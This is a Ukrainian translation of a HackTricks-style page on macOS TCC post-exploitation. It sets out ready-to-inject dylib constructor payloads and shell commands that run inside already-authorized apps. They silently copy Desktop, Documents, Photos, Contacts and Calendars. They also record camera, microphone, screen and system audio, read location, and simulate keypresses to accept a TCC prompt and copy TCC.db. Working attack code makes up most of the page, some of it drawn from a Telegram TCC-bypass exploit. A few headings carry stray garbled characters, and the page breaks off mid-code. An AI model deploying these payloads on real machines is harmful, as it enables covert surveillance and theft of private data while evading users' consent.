# <span class="translation-source-anchor" id="macos-tcc-payloads"></span>Корисні навантаження TCC у macOS

{{#include ../../../../banners/hacktricks-training.md}}

> [!TIP]
> Рішення TCC прив’язані до **ідентичності процесу**, який запитує доступ до ресурсу. Після експлуатації зазвичай прагнуть **впровадити ці корисні навантаження в уже схвалену програму** (або в інший спосіб виконати їх у контексті її пакета / підпису), а не запускати нову допоміжну програму, яка викличе власний запит дозволу.
>
> Для **запису екрана**, **моніторингу введення** та **синтетичного введення** сучасна macOS також надає явні API для попередньої перевірки / запиту дозволу, як-от `CGPreflightScreenCaptureAccess`, `CGRequestScreenCaptureAccess`, `CGRequestListenEventAccess` і `CGRequestPostEventAccess`.

> [!WARNING]
> Цей шлях атаки досі цілком реалістичний: нещодавні дослідження викрадення дозволів у програмах Microsoft для macOS показали, що **слабка перевірка бібліотек / завантаження плагінів** може дозволити зловмиснику повторно використовувати вже надані цільовій програмі дозволи TCC на **камеру**, **мікрофон** та інші ресурси без повторного запиту.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="швидкий-triage-перед-використанням-payload"></span><span class="translation-source-anchor" id="quick-triage-before-using-a-payload"></span>Швидке сортування перед використанням корисного навантаження

Нещодавні дослідження викрадення дозволів знову підтверджують той самий порядок дій: спочатку знайдіть програму, яка вже має потрібний вам дозвіл TCC, а потім перевірте, чи є вона реалістичною ціллю для впровадження.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "select service, client from access where auth_value=2 and service in ('kTCCServiceCamera','kTCCServiceMicrophone','kTCCServiceScreenCapture','kTCCServiceAccessibility') order by service, client;"

codesign -d --entitlements :- /Applications/Target.app 2>/dev/null | \
  egrep 'disable-library-validation|allow-dyld-environment-variables'
```

Якщо ціль також завантажує плагіни / фреймворки, контрольовані зловмисником, ці корисні навантаження стають значно цікавішими. Щоб дізнатися більше про ідеї подальшої експлуатації після проникнення у вже авторизований процес, перегляньте [цю пов’язану сторінку](macos-tcc-credential-and-data-theft.md).

### <span class="translation-source-anchor" id="desktop"></span>Робочий стіл

- **Entitlement**: Немає
- **TCC**: kTCCServiceSystemPolicyDesktopFolder

{{#tabs}}
{{#tab name="ObjetiveC"}}
Скопіюйте `$HOME/Desktop` до `/tmp/desktop`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Desktop"];
    NSString *tmpPhotosPath = @"/tmp/desktop";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Скопіюйте `$HOME/Desktop` до `/tmp/desktop`.

```bash
cp -r "$HOME/Desktop" "/tmp/desktop"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="documents"></span>Документи

- **Право доступу**: None
- **TCC**: `kTCCServiceSystemPolicyDocumentsFolder`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Скопіюйте `$HOME/Documents` до `/tmp/documents`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *tmpPhotosPath = @"/tmp/documents";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Скопіюйте `$HOME/`Documents до `/tmp/documents`.

```bash
cp -r "$HOME/Documents" "/tmp/documents"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="downloads"></span>Завантаження

- **Entitlement**: Немає
- **TCC**: `kTCCServiceSystemPolicyDownloadsFolder`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Скопіюйте `$HOME/Downloads` до `/tmp/downloads`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Downloads"];
    NSString *tmpPhotosPath = @"/tmp/downloads";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Скопіюйте `$HOME/Downloads` до `/tmp/downloads`.

```bash
cp -r "$HOME/Downloads" "/tmp/downloads"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="бібліотека-photos"></span><span class="translation-source-anchor" id="photos-library"></span>Бібліотека «Фото»

- **Право доступу**: `com.apple.security.personal-information.photos-library`
- **TCC**: `kTCCServicePhotos`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Скопіюйте `$HOME/Pictures/Photos Library.photoslibrary` до `/tmp/photos`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Pictures/Photos Library.photoslibrary"];
    NSString *tmpPhotosPath = @"/tmp/photos";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Скопіюйте `$HOME/Pictures/Photos Library.photoslibrary` до `/tmp/photos`.

```bash
cp -r "$HOME/Pictures/Photos Library.photoslibrary" "/tmp/photos"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="contacts"></span>Контакти

- **Entitlement**: `com.apple.security.personal-information.addressbook`
- **TCC**: `kTCCServiceAddressBook`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Скопіюйте `$HOME/Library/Application Support/AddressBook` до `/tmp/contacts`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Application Support/AddressBook"];
    NSString *tmpPhotosPath = @"/tmp/contacts";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Скопіюйте `$HOME/Library/Application Support/AddressBook` до `/tmp/contacts`.

```bash
cp -r "$HOME/Library/Application Support/AddressBook" "/tmp/contacts"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="calendar"></span>Календар

- **Право**: `com.apple.security.personal-information.calendars`
- **TCC**: `kTCCServiceCalendar`

{{#tabs}}
{{#tab name="ObjectiveC"}}
Скопіюйте `$HOME/Library/Calendars` до `/tmp/calendars`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Calendars/"];
    NSString *tmpPhotosPath = @"/tmp/calendars";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Скопіюйте `$HOME/Library/Calendars` до `/tmp/calendars`.

```bash
cp -r "$HOME/Library/Calendars" "/tmp/calendars"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="camera"></span>Камера

- **Право доступу**: `com.apple.security.device.camera`
- **TCC**: `kTCCServiceCamera`

{{#tabs}}
{{#tab name="ObjetiveC - Record"}}
Записати відео тривалістю 3 секунди та зберегти його в **`/tmp/recording.mov`**<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// gcc -framework Foundation -framework AVFoundation -dynamiclib CamTest.m -o CamTest.dylib
// Code from: https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4

@interface VideoRecorder : NSObject <AVCaptureFileOutputRecordingDelegate>
@property (strong, nonatomic) AVCaptureSession *captureSession;
@property (strong, nonatomic) AVCaptureDeviceInput *videoDeviceInput;
@property (strong, nonatomic) AVCaptureMovieFileOutput *movieFileOutput;
- (void)startRecording;
- (void)stopRecording;
@end
@implementation VideoRecorder
- (instancetype)init {
    self = [super init];
    if (self) {
        [self setupCaptureSession];
    }
    return self;
}
- (void)setupCaptureSession {
    self.captureSession = [[AVCaptureSession alloc] init];
    self.captureSession.sessionPreset = AVCaptureSessionPresetHigh;
    AVCaptureDevice *videoDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    NSError *error;
    self.videoDeviceInput = [[AVCaptureDeviceInput alloc] initWithDevice:videoDevice error:&error];
    if (error) {
        NSLog(@"Error setting up video device input: %@", [error localizedDescription]);
        return;
    }
    if ([self.captureSession canAddInput:self.videoDeviceInput]) {
        [self.captureSession addInput:self.videoDeviceInput];
    }
    self.movieFileOutput = [[AVCaptureMovieFileOutput alloc] init];
    if ([self.captureSession canAddOutput:self.movieFileOutput]) {
        [self.captureSession addOutput:self.movieFileOutput];
    }
}
- (void)startRecording {
    [self.captureSession startRunning];
    NSString *outputFilePath = @"/tmp/recording.mov";
    NSURL *outputFileURL = [NSURL fileURLWithPath:outputFilePath];
    [self.movieFileOutput startRecordingToOutputFileURL:outputFileURL recordingDelegate:self];
    NSLog(@"Recording started");
}
- (void)stopRecording {
    [self.movieFileOutput stopRecording];
    [self.captureSession stopRunning];
    NSLog(@"Recording stopped");
}
#pragma mark - AVCaptureFileOutputRecordingDelegate
- (void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
      fromConnections:(NSArray<AVCaptureConnection *> *)connections
                error:(NSError *)error {
    if (error) {
        NSLog(@"Recording failed: %@", [error localizedDescription]);
    } else {
        NSLog(@"Recording finished successfully. Saved to %@", outputFileURL.path);
    }
}
@end
__attribute__((constructor))
static void myconstructor(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    VideoRecorder *videoRecorder = [[VideoRecorder alloc] init];
    [videoRecorder startRecording];
    [NSThread sleepForTimeInterval:3.0];
    [videoRecorder stopRecording];
    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:3.0]];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check"}}
Перевірте, чи має програма доступ до камери.<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// gcc -framework Foundation -framework AVFoundation -dynamiclib CamTest.m -o CamTest.dylib
// Code from https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4

@interface CameraAccessChecker : NSObject
+ (BOOL)hasCameraAccess;
@end
@implementation CameraAccessChecker
+ (BOOL)hasCameraAccess {
    AVAuthorizationStatus status = [AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeVideo];
    if (status == AVAuthorizationStatusAuthorized) {
        NSLog(@"[+] Access to camera granted.");
        return YES;
    } else {
        NSLog(@"[-] Access to camera denied.");
        return NO;
    }
}
@end
__attribute__((constructor))
static void telegram(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    [CameraAccessChecker hasCameraAccess];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Prompt"}}
Викличте запит щодо доступу до камери, якщо поточний процес усе ще має стан `NotDetermined`.<sup>[[3]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>
#import <dispatch/dispatch.h>
__attribute__((constructor))
static void camprompt(int argc, const char **argv) {
    if ([AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeVideo] != AVAuthorizationStatusNotDetermined) return;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeVideo completionHandler:^(BOOL granted) {
        NSLog(@"Camera prompt result: %@", granted ? @"granted" : @"denied");
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
}
```

{{#endtab}}

{{#tab name="Shell"}}
Зробіть фото за допомогою камери

```bash
ffmpeg -framerate 30 -f avfoundation -i "0" -frames:v 1 /tmp/capture.jpg
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="microphone"></span>Мікрофон

- **Право доступу**: **com.apple.security.device.audio-input**
- **TCC**: `kTCCServiceMicrophone`

{{#tabs}}
{{#tab name="ObjetiveC - Record"}}
Записати 5 с аудіо та зберегти його в `/tmp/recording.m4a`<sup>[[6]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// Code from https://www.vicarius.io/vsociety/posts/cve-2023-26818-exploit-macos-tcc-bypass-w-telegram-part-1-2
// gcc -dynamiclib -framework Foundation -framework AVFoundation Micexploit.m -o Micexploit.dylib

@interface AudioRecorder : NSObject <AVCaptureFileOutputRecordingDelegate>

@property (strong, nonatomic) AVCaptureSession *captureSession;
@property (strong, nonatomic) AVCaptureDeviceInput *audioDeviceInput;
@property (strong, nonatomic) AVCaptureMovieFileOutput *audioFileOutput;

- (void)startRecording;
- (void)stopRecording;

@end

@implementation AudioRecorder

- (instancetype)init {
    self = [super init];
    if (self) {
        [self setupCaptureSession];
    }
    return self;
}

- (void)setupCaptureSession {
    self.captureSession = [[AVCaptureSession alloc] init];
    self.captureSession.sessionPreset = AVCaptureSessionPresetHigh;

    AVCaptureDevice *audioDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeAudio];
    NSError *error;
    self.audioDeviceInput = [[AVCaptureDeviceInput alloc] initWithDevice:audioDevice error:&error];

    if (error) {
        NSLog(@"Error setting up audio device input: %@", [error localizedDescription]);
        return;
    }

    if ([self.captureSession canAddInput:self.audioDeviceInput]) {
        [self.captureSession addInput:self.audioDeviceInput];
    }

    self.audioFileOutput = [[AVCaptureMovieFileOutput alloc] init];

    if ([self.captureSession canAddOutput:self.audioFileOutput]) {
        [self.captureSession addOutput:self.audioFileOutput];
    }
}

- (void)startRecording {
    [self.captureSession startRunning];
    NSString *outputFilePath = [NSTemporaryDirectory() stringByAppendingPathComponent:@"recording.m4a"];
    NSURL *outputFileURL = [NSURL fileURLWithPath:outputFilePath];
    [self.audioFileOutput startRecordingToOutputFileURL:outputFileURL recordingDelegate:self];
    NSLog(@"Recording started");
}

- (void)stopRecording {
    [self.audioFileOutput stopRecording];
    [self.captureSession stopRunning];
    NSLog(@"Recording stopped");
}

#pragma mark - AVCaptureFileOutputRecordingDelegate

- (void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
      fromConnections:(NSArray<AVCaptureConnection *> *)connections
                error:(NSError *)error {
    if (error) {
        NSLog(@"Recording failed: %@", [error localizedDescription]);
    } else {
        NSLog(@"Recording finished successfully. Saved to %@", outputFileURL.path);
    }
    NSLog(@"Saved to %@", outputFileURL.path);
}

@end

__attribute__((constructor))
static void myconstructor(int argc, const char **argv) {

    freopen("/tmp/logs.txt", "a", stderr);
    AudioRecorder *audioRecorder = [[AudioRecorder alloc] init];

    [audioRecorder startRecording];
    [NSThread sleepForTimeInterval:5.0];
    [audioRecorder stopRecording];

    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:1.0]];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check"}}
Перевірте, чи має застосунок доступ до мікрофона.<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// From https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4
// gcc -framework Foundation -framework AVFoundation -dynamiclib MicTest.m -o MicTest.dylib

@interface MicrophoneAccessChecker : NSObject
+ (BOOL)hasMicrophoneAccess;
@end
@implementation MicrophoneAccessChecker
+ (BOOL)hasMicrophoneAccess {
    AVAuthorizationStatus status = [AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeAudio];
    if (status == AVAuthorizationStatusAuthorized) {
        NSLog(@"[+] Access to microphone granted.");
        return YES;
    } else {
        NSLog(@"[-] Access to microphone denied.");
        return NO;
    }
}
@end
__attribute__((constructor))
static void telegram(int argc, const char **argv) {
    [MicrophoneAccessChecker hasMicrophoneAccess];
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Prompt"}}
Викликати запит на доступ до мікрофона, якщо для поточного процесу все ще встановлено значення `NotDetermined`.<sup>[[3]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>
#import <dispatch/dispatch.h>
__attribute__((constructor))
static void micprompt(int argc, const char **argv) {
    if ([AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeAudio] != AVAuthorizationStatusNotDetermined) return;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeAudio completionHandler:^(BOOL granted) {
        NSLog(@"Microphone prompt result: %@", granted ? @"granted" : @"denied");
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
}
```

{{#endtab}}

{{#tab name="Shell"}}
Запишіть 5-секундний аудіозапис і збережіть його в `/tmp/recording.wav`】【。

```bash
# Check the microphones
ffmpeg -f avfoundation -list_devices true -i ""
# Use microphone from index 1 from the previous list to record
ffmpeg -f avfoundation -i ":1" -t 5 /tmp/recording.wav
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="system-audio-core-audio-process-taps"></span>Системне аудіо (відводи процесів Core Audio)

- **Право**: Немає спеціального права на захоплення системного аудіо для клієнта без ізольованого середовища (звичайні обмеження ізольованого середовища все одно діють)
- **Опис використання**: `NSAudioCaptureUsageDescription`
- **TCC**: Запис системного аудіо (незалежний від дозволу на використання мікрофона)

У **macOS 14.2+** відводи процесів Core Audio можуть копіювати вихідне аудіо вибраних процесів, групи процесів або загального міксу без встановлення віртуального драйвера петлі зворотного зв’язку. Низькорівневий ланцюжок такий: `CATapDescription` -> `AudioHardwareCreateProcessTap` -> приватний агрегатний пристрій -> `AudioDeviceIOProc`; перша спроба почати запис через агрегат, що містить відвід, змушує macOS запросити доступ до запису системного аудіо. Пакет має містити `NSAudioCaptureUsageDescription`, інакше процес надання згоди не працюватиме належним чином.<sup>[[7]](#references)</sup>

Для швидкого пейлоада [`catap`](https://github.com/sbetko/catap) об’єднує відвід, агрегатний пристрій, зворотний виклик IO, записувач WAV і життєвий цикл очищення:<sup>[[8]](#references)</sup>

```bash
python3 -m venv /tmp/catap-env
source /tmp/catap-env/bin/activate
pip install catap
catap list-apps
catap record Safari -d 10 -o /tmp/safari.wav
catap record --system -d 10 -o /tmp/system-mix.wav
```

> [!WARNING]
> TCC пов’язує захоплення аудіо з CLI із **застосунком термінала, у якому він працює**, а не лише з процесом Python. Без дозволу на запис системного аудіо граф Core Audio може запуститися й передавати буфери правильного розміру, але **заповнені нулями** — це легко помилково сприйняти як успішний запис тихого джерела. Надайте дозвіл застосунку-хосту, перезапустіть його й повторіть перевірку з джерелом, про яке відомо, що воно відтворює звук; `catap` також повідомляє, якщо запис містив лише тишу.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="розташування"></span><span class="translation-source-anchor" id="location"></span>Місцезнаходження

> [!TIP]
> Щоб застосунок отримав доступ до місцезнаходження, **Служби геолокації** (у розділі «Приватність і безпека») **мають бути ввімкнені**; інакше він не зможе отримати до нього доступ.

- **Право доступу**: `com.apple.security.personal-information.location`
- **TCC**: Надано у `/var/db/locationd/clients.plist`

{{#tabs}}
{{#tab name="ObjectiveC"}}
Запишіть місцезнаходження у `/tmp/logs.txt`

```objectivec
#include <syslog.h>
#include <stdio.h>
#import <Foundation/Foundation.h>
#import <CoreLocation/CoreLocation.h>

@interface LocationManagerDelegate : NSObject <CLLocationManagerDelegate>
@end

@implementation LocationManagerDelegate

- (void)locationManager:(CLLocationManager *)manager didUpdateLocations:(NSArray<CLLocation *> *)locations {
    CLLocation *location = [locations lastObject];
    NSLog(@"Current location: %@", location);
    exit(0); // Exit the program after receiving the first location update
}

- (void)locationManager:(CLLocationManager *)manager didFailWithError:(NSError *)error {
    NSLog(@"Error getting location: %@", error);
    exit(1); // Exit the program on error
}

@end

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSLog(@"Getting location");
    CLLocationManager *locationManager = [[CLLocationManager alloc] init];
    LocationManagerDelegate *delegate = [[LocationManagerDelegate alloc] init];
    locationManager.delegate = delegate;

    [locationManager requestWhenInUseAuthorization]; // or use requestAlwaysAuthorization
    [locationManager startUpdatingLocation];

    NSRunLoop *runLoop = [NSRunLoop currentRunLoop];
    while (true) {
        [runLoop runUntilDate:[NSDate dateWithTimeIntervalSinceNow:1.0]];
    }

    NSLog(@"Location completed successfully.");
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
}
```

{{#endtab}}

{{#tab name="Shell"}}
Отримайте поточне розташування з оболонки.<sup>[[2]](#references)</sup>

```bash
# Fast option: use a dedicated CoreLocation CLI helper
brew install --cask corelocationcli
CoreLocationCLI --json

# Keep printing updates while the device moves
CoreLocationCLI --watch --format '%latitude %longitude %speed %time'
```

> [!TIP]
> Це все ще залежить від того, чи ввімкнено **Служби геолокації** та чи отримав інструмент / термінал схвалення TCC. `CoreLocationCLI` також покладається на позиціювання за допомогою Wi-Fi на більшості комп’ютерів Mac, тому вимкнений Wi-Fi часто призводить до `kCLErrorDomain error 0`.

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="screen-recording"></span>Запис екрана

- **Право**: Жодне
- **TCC**: `kTCCServiceScreenCapture`

{{#tabs}}
{{#tab name="ObjectiveC"}}
Записати головний екран протягом 5 с у `/tmp/screen.mov`

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// clang -framework Foundation -framework AVFoundation -framework CoreVideo -framework CoreMedia -framework CoreGraphics -o ScreenCapture ScreenCapture.m

@interface MyRecordingDelegate : NSObject <AVCaptureFileOutputRecordingDelegate>
@end

@implementation MyRecordingDelegate

- (void)captureOutput:(AVCaptureFileOutput *)output
    didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
    fromConnections:(NSArray *)connections
    error:(NSError *)error {
    if (error) {
        NSLog(@"Recording error: %@", error);
    } else {
        NSLog(@"Recording finished successfully.");
    }
    exit(0);
}

@end

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
    AVCaptureSession *captureSession = [[AVCaptureSession alloc] init];
    AVCaptureScreenInput *screenInput = [[AVCaptureScreenInput alloc] initWithDisplayID:CGMainDisplayID()];
    if ([captureSession canAddInput:screenInput]) {
        [captureSession addInput:screenInput];
    }

    AVCaptureMovieFileOutput *fileOutput = [[AVCaptureMovieFileOutput alloc] init];
    if ([captureSession canAddOutput:fileOutput]) {
        [captureSession addOutput:fileOutput];
    }

    [captureSession startRunning];

    MyRecordingDelegate *delegate = [[MyRecordingDelegate alloc] init];
    [fileOutput startRecordingToOutputFileURL:[NSURL fileURLWithPath:@"/tmp/screen.mov"] recordingDelegate:delegate];

    // Run the loop for 5 seconds to capture
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [fileOutput stopRecording];
    });

    CFRunLoopRun();
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check / Prompt"}}
Перевірте, чи може поточний процес знімати екран і, за потреби, викликати запит TCC.

```objectivec
#import <Foundation/Foundation.h>
#import <CoreGraphics/CoreGraphics.h>

// clang -framework Foundation -framework CoreGraphics -dynamiclib ScreenCheck.m -o ScreenCheck.dylib

__attribute__((constructor))
static void screencheck(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    BOOL allowed = CGPreflightScreenCaptureAccess();
    if (!allowed) {
        allowed = CGRequestScreenCaptureAccess();
    }
    NSLog(@"Screen capture access: %@", allowed ? @"granted" : @"denied");
    fclose(stderr);
}
```

{{#endtab}}

{{#tab name="Shell"}}
Записати головний екран протягом 5 с】【。

```bash
screencapture -V 5 /tmp/screen.mov
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> У **macOS 12.3+** `ScreenCaptureKit` зазвичай є кращим примітивом постексплуатації, ніж `AVCaptureScreenInput`: він підтримує високопродуктивну потокову передачу, захоплення окремих кадрів за допомогою `SCScreenshotManager` і потокову передачу **системного аудіо**. В останніх оновленнях `ScreenCaptureKit` також додано `captureMicrophone` / `microphoneCaptureDeviceID` у `SCStreamConfiguration`, а також `SCRecordingOutput` для безпосереднього запису у файл, тож один перехоплений клієнт захоплення екрана може напряму зберігати зображення з екрана й системне аудіо, а також додавати звук із мікрофона, якщо процес має і `kTCCServiceMicrophone`.<sup>[[4]](#references)</sup> Щоб дізнатися про інші примітиви зловживання сеансом робочого столу, перегляньте [цю пов’язану сторінку](../macos-input-monitoring-screen-capture-accessibility.md).

### <span class="translation-source-anchor" id="accessibility"></span>Спеціальні можливості

- **Entitlement**: Немає
- **TCC**: `kTCCServiceAccessibility`

Скористайтеся привілеєм TCC, щоб прийняти керування Finder, натиснувши Enter, і таким чином обійти TCC.

{{#tabs}}
{{#tab name="Accept TCC"}}

```objectivec
#import <Foundation/Foundation.h>
#import <ApplicationServices/ApplicationServices.h>
#import <OSAKit/OSAKit.h>

// clang -framework Foundation -framework ApplicationServices -framework OSAKit -o ParallelScript ParallelScript.m
// TODO: Improve to monitor the foreground app and press enter when TCC appears

void SimulateKeyPress(CGKeyCode keyCode) {
    CGEventRef keyDownEvent = CGEventCreateKeyboardEvent(NULL, keyCode, true);
    CGEventRef keyUpEvent = CGEventCreateKeyboardEvent(NULL, keyCode, false);
    CGEventPost(kCGHIDEventTap, keyDownEvent);
    CGEventPost(kCGHIDEventTap, keyUpEvent);
    if (keyDownEvent) CFRelease(keyDownEvent);
    if (keyUpEvent) CFRelease(keyUpEvent);
}

void RunAppleScript() {
    NSLog(@"Starting AppleScript");
    NSString *scriptSource = @"tell application \"Finder\"\n"
                             "set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias\n"
                             "set targetFolder to POSIX file \"/tmp\" as alias\n"
                             "duplicate file sourceFile to targetFolder with replacing\n"
                             "end tell\n";

    NSDictionary *errorDict = nil;
